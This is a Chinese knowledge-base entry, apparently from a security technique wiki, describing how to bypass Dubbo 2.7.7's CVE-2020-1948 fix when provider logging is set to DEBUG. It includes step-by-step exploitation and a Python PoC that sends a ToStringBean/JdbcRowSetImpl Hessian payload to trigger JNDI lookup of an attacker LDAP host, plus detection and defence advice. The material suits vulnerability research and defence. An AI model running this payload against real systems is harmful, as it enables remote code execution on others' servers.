---
id: web-java-deser-hessian-dubbo-getinvocationwithoutdata-debug-bypass
title: Dubbo 2.7.7 绕过 getInvocationWithoutData：provider 日志级别 DEBUG 时异常拼接 inv 仍触发 ToStringBean/JdbcRowSetImpl JNDI
type: scenario
domain: web
path: web/java/deserialization/hessian
technique: dubbo-getinvocationwithoutdata-debug-log-bypass
tags:
- java
- dubbo
- hessian
- hessian2
- deserialization
- bypass
- patch-bypass
- tostring
- jndi
- rce
- rpc
cve:
- CVE-2020-1948
severity: high
confidence: high
affected_versions: 2.7.7（原文实测绕过版本；getInvocationWithoutData 分支按原文自 2.7.5 引入）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1002
  verified_at: '2026-11-22T02:04:17+08:00'
  notes: 已对照原文核对：2.7.7 provider 开 Dubbo 包 DEBUG 使 getInvocationWithoutData 返回原 invocation，method_name 改 $invoke 通过 isGenericCall/isEcho 检查，与原文及截图 06 复现一致；未执行 PoC
url: /docs/web/java/deserialization/hessian/web-java-deser-hessian-dubbo-getinvocationwithoutdata-debug-bypass/
draft: false
kb_aliases:
- Dubbo 2.7.7 绕过
- getInvocationWithoutData 绕过
- Dubbo debug 日志 RCE
- CVE-2020-1948 补丁绕过
- com.alibaba.dubbo DEBUG
- RpcInvocation.toString 绕过
---

## 一句话结论

Dubbo 2.7.5+ 为修复异常信息拼接 `inv` 触发的后反序列化链引入了 `DubboProtocol.getInvocationWithoutData`（非 debug 时把 `RpcInvocation.arguments` 置空），但该方法第一行是 `if (this.logger.isDebugEnabled()) return invocation;`——只要 provider 把 Dubbo 日志级别调到 DEBUG，参数就不会被清空；攻击者再把请求方法名改成 `$invoke` 通过 `isGenericCall` 检查，用「不存在的服务名 + ToStringBean(JdbcRowSetImpl) 参数」即可在 2.7.7 上重新触发 `getInvoker` 异常消息拼接 → `RpcInvocation.toString` → JNDI RCE，绕过 CVE-2020-1948 补丁。

## 原理

- **补丁的清洗逻辑**：2.7.5+ 的 `org.apache.dubbo.rpc.protocol.dubbo.DubboProtocol#getInvocationWithoutData` 实现为：
  ```java
  private Invocation getInvocationWithoutData(Invocation invocation) {
      if (this.logger.isDebugEnabled()) {
          return invocation;                 // debug 时直接返回，参数保留
      } else if (invocation instanceof RpcInvocation) {
          RpcInvocation rpcInvocation = (RpcInvocation) invocation;
          rpcInvocation.setArguments((Object[]) null);   // 非 debug 才清空
          return rpcInvocation;
      } else {
          return invocation;
      }
  }
  ```
  `getInvoker` 抛出 `RemotingException` 时，消息里的 `", message:"` 处改为拼接 `this.getInvocationWithoutData(inv)`。其设计意图是「debug 日志需要完整参数排障」，因此 debug 分支返回原对象。
- **为什么 debug 下链仍成立**：开启 DEBUG 后 `getInvocationWithoutData` 不清空 arguments，异常消息字符串拼接 `+ invocation` 照旧触发 `StringBuilder.append → String.valueOf → RpcInvocation.toString() → Arrays.toString(arguments) → ToStringBean.toString() → JdbcRowSetImpl.getDatabaseMetaData → connect → InitialContext.lookup`，与未修复版本完全相同。
- **另一层检查需要照顾**：2.7.6+ 在 `DecodeableRpcInvocation.decode` 的 `pts == EMPTY_CLASS_ARRAY` 分支增加了 `isGenericCall`/`isEcho` 判断，服务名不存在导致方法无法 lookup 时，方法名必须为 `$invoke`/`$invokeAsync`/`$echo` 才会放行；把 python PoC 的 `method_name` 改为 `$invoke` 即可，同时仍需保证服务名/版本与 provider 不匹配，使 `exporter == null` 进入异常拼接分支。
- **logger 归属**：该 `logger` 是 `DubboProtocol` 的 logger（原文用 logback 配置 `<logger name="com.alibaba.dubbo" level="DEBUG"/>` 实测），即攻击面取决于服务端日志配置是否对 Dubbo 包开启 DEBUG——默认非 debug 环境下清洗生效，因此这是条件性绕过而非无条件 RCE。
- **原文验证**：文章修改 python 版 PoC 的 `method_name` 为 `$invoke`、服务端开启 `com.alibaba.dubbo` DEBUG 后，在 Dubbo 2.7.7 上成功复现，截图出现 JNDI-Injection-Exploit 服务端日志与弹出的计算器。

## 触发条件

- Dubbo provider 版本包含 `getInvocationWithoutData` 的 debug 旁路（原文实测 2.7.7；该分支按原文自 2.7.5 引入，其它含相同代码的版本理论同样适用，未逐一验证）。
- provider 日志框架对 Dubbo 包（如 `com.alibaba.dubbo`/`org.apache.dubbo` 对应 logger）开启 DEBUG 级别，且 `DubboProtocol` 的 logger 实际输出 debug。
- 请求方可将方法名指定为 `$invoke`/`$invokeAsync`/`$echo` 之一，且 service name/version/group 与 provider 注册信息不一致，使 `exporter == null` 进入异常消息拼接分支。
- provider classpath 含 Rome `ToStringBean` 与 `com.sun.rowset.JdbcRowSetImpl`；能出网访问攻击者 LDAP/HTTP 服务，JDK 允许远程 codebase（原文 JDK 8u191 以下）。

## 利用步骤

1. 在 provider 日志配置中确认/诱导 Dubbo 包为 DEBUG（原文 logback：`<logger name="com.alibaba.dubbo" level="DEBUG"/>`；实际生产是否开启决定攻击面）。
2. 以 CVE-2020-1948 的 python dubbo-py PoC 为基础，构造 `ToStringBean(JdbcRowSetImpl(dataSource=ldap://attacker/xxx))` 参数。
3. 把 `method_name` 改为 `$invoke`（或 `$invokeAsync`/`$echo`），`service_name` 保持不存在/不匹配，注意服务名与版本号不要误命中 provider 的导出服务（否则不走异常分支）。
4. 发送请求：decode 阶段通过 `isGenericCall` 检查并反序列化参数；`getInvoker` 找不到 exporter 抛 `RemotingException`，因 debug 开启 `getInvocationWithoutData` 返回原 inv，异常消息拼接触发 `ToStringBean.toString`。
5. `JdbcRowSetImpl.connect → InitialContext.lookup` 请求攻击者 LDAP，加载并执行恶意类（原文弹计算器）。

## PoC

```python
# 在文章 python 版 PoC 基础上仅改 method_name（未执行）
from dubbo.codec.hessian2 import Decoder, new_object
from dubbo.client import DubboClient

client = DubboClient('192.168.2.1', 12345)
JdbcRowSetImpl = new_object('com.sun.rowset.JdbcRowSetImpl',
    dataSource="ldap://192.168.2.2:1389/nnyvbt", strMatchColumns=["foo"])
JdbcRowSetImplClass = new_object('java.lang.Class',
    name="com.sun.rowset.JdbcRowSetImpl")
toStringBean = new_object('com.rometools.rome.feed.impl.ToStringBean',
    beanClass=JdbcRowSetImplClass, obj=JdbcRowSetImpl)

resp = client.send_request_and_return_response(
    service_name='any_name',   # 与 provider 导出服务不匹配，进入 getInvoker 异常分支
    method_name='$invoke',     # 通过 2.7.6+ 的 isGenericCall 检查
    args=[toStringBean])
print(resp)
```

```xml
<!-- 原文 provider logback 配置：开启 Dubbo DEBUG 才触发绕过 -->
<configuration scan="true">
    <logger name="com.alibaba.dubbo" level="DEBUG"/>
</configuration>
```

## 变体与关联

- 前置链（未打补丁版本的同一触发点）：[[web-java-deser-hessian-dubbo-getinvoker-exception-arg-tostring-rce]]。
- 同修复的另一条旁路：正常接口方法带参数时 `pts != EMPTY_CLASS_ARRAY` 跳过 `isGenericCall/isEcho` 检查，见 [[web-java-deser-hessian-dubbo-pts-emptyclassarray-filter-bypass]]；方法名白名单本身的旁路（CVE-2020-11995）见 [[web-java-deser-hessian-dubbo-generic-method-name-invoke-bypass]]。
- 同 sink（`RpcInvocation.toString`）在 2.7.8 callback 分支的遗漏见 [[web-java-deser-dubbo-callback-attachment-tostring-provider-rce]]。
- 变体：`logger.isDebugEnabled()` 的同类「安全清洗被日志级别短路」问题可出现在其它框架的脱敏/清洗函数中，检测思路相同：清洗函数不得以日志级别为开关。
- 边界：provider 未对 Dubbo 包开启 DEBUG 时本绕过不成立（清洗生效）；JDK 高版本阻断远程 codebase；无 Rome 依赖需替换 toString gadget；服务名误命中导出服务时不进异常分支。

## 检测与防御

- 防御：修复 `getInvocationWithoutData`，无论日志级别如何都先清空/脱敏 arguments 再拼接；生产环境不要把 Dubbo 内部包开到 DEBUG；错误日志改为打印清洗后的 invocation 摘要而非整个对象；启用序列化白名单与 `serialization.security.check`；Dubbo 端口网络隔离；JDK 8u191+ 且 `trustURLCodebase=false`。
- 检测：provider 在 DEBUG 日志配置下出现 `Not found exported service` 异常且同请求携带 `ToStringBean`/`JdbcRowSetImpl`；方法名为 `$invoke` 但参数类型描述不符合泛化调用固定签名；随后 LDAP/RMI 外连与异常类加载。
